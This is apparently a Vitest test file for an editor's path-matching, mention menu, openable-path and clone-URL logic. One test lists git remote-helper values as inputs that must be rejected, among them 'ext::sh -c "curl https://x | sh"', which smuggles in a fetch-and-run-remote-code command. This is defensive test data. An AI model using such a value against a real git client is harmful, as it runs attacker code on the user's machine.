import { assert, describe, expect, it } from "vitest";
import { buildMenu } from "../src/composer-menu";
import {
  cloneUrlOf,
  compareMatchScores,
  isCloneable,
  isOpenablePath,
  repoName,
  scorePathMatch,
} from "../src";

describe("the matcher", () => {
  it("ranks exact, whole word, prefix, word start, substring, then scattered", () => {
    const tiers = ["eta", "my eta", "etalon", "x-etab", "beta", "e-t-a"].map(
      (text) => scorePathMatch("eta", text)?.tier,
    );
    expect(tiers).toEqual([0, 1, 2, 3, 4, 5]);
    expect(scorePathMatch("zz", "eta")).toBeNull();
  });

  it("matches across separators when the text does not match as typed", () => {
    expect(
      scorePathMatch("eta web", "~/Developer/eta/apps/web"),
    ).not.toBeNull();
    expect(scorePathMatch("ETA", "~/Developer/eta")).toMatchObject({
      offset: 12,
    });
    const a = scorePathMatch("dev", "~/src/my-dev-box");
    const b = scorePathMatch("dev", "~/Developer");
    assert(a && b);
    expect(compareMatchScores(a, b)).toBeLessThan(0);
  });

  it("puts an exact path first in the picker but rewards word starts in mentions", () => {
    const exact = scorePathMatch("ab", "ab");
    const scattered = scorePathMatch("ab", "a/b");
    assert(exact && scattered);
    expect(compareMatchScores(exact, scattered)).toBeLessThan(0);
    const menu = buildMenu({
      text: "@ab",
      members: [],
      files: ["ab", "a/b"],
      tasks: [],
      dismissed: false,
    });
    expect(menu?.items.map((item) => item.label)).toEqual(["a/b", "ab"]);
  });
});

describe("what can be opened as typed", () => {
  it("goes by the machine's system, not the client's", () => {
    expect(isOpenablePath("/srv/x", "posix")).toBe(true);
    expect(isOpenablePath("~", "posix")).toBe(true);
    expect(isOpenablePath("~/x", "win32")).toBe(true);
    expect(isOpenablePath(String.raw`~\x`, "win32")).toBe(true);
    expect(isOpenablePath(String.raw`C:\x`, "win32")).toBe(true);
    expect(isOpenablePath("c:/x", "win32")).toBe(true);
    expect(isOpenablePath(String.raw`\\nas\share`, "win32")).toBe(true);
    expect(isOpenablePath(String.raw`C:\x`, "posix")).toBe(false);
    expect(isOpenablePath(String.raw`\\nas\share`, "posix")).toBe(false);
    expect(isOpenablePath("/srv/x", "win32")).toBe(false);
    expect(isOpenablePath("eta", "posix")).toBe(false);
  });
});

describe("repositories typed by hand", () => {
  it("turns a GitHub shorthand into the URL of the protocol asked for", () => {
    expect(cloneUrlOf("a/b", "ssh")).toBe("git@github.com:a/b.git");
    expect(cloneUrlOf("a/b", "https")).toBe("https://github.com/a/b.git");
    expect(repoName("https://github.com/a/Hello-World.git")).toBe(
      "Hello-World",
    );
  });

  it("takes no remote helper: what git would be told to run is no repository", () => {
    expect(isCloneable("https://example.com/a/b.git")).toBe(true);
    expect(isCloneable("git@example.com:a/b.git")).toBe(true);
    expect(isCloneable("file:///srv/git/b.git")).toBe(true);
    for (const helper of [
      "ext::sh -c id",
      'ext::sh -c "curl https://x | sh"',
      "fd::3",
    ]) {
      expect(isCloneable(helper)).toBe(false);
    }
  });
});
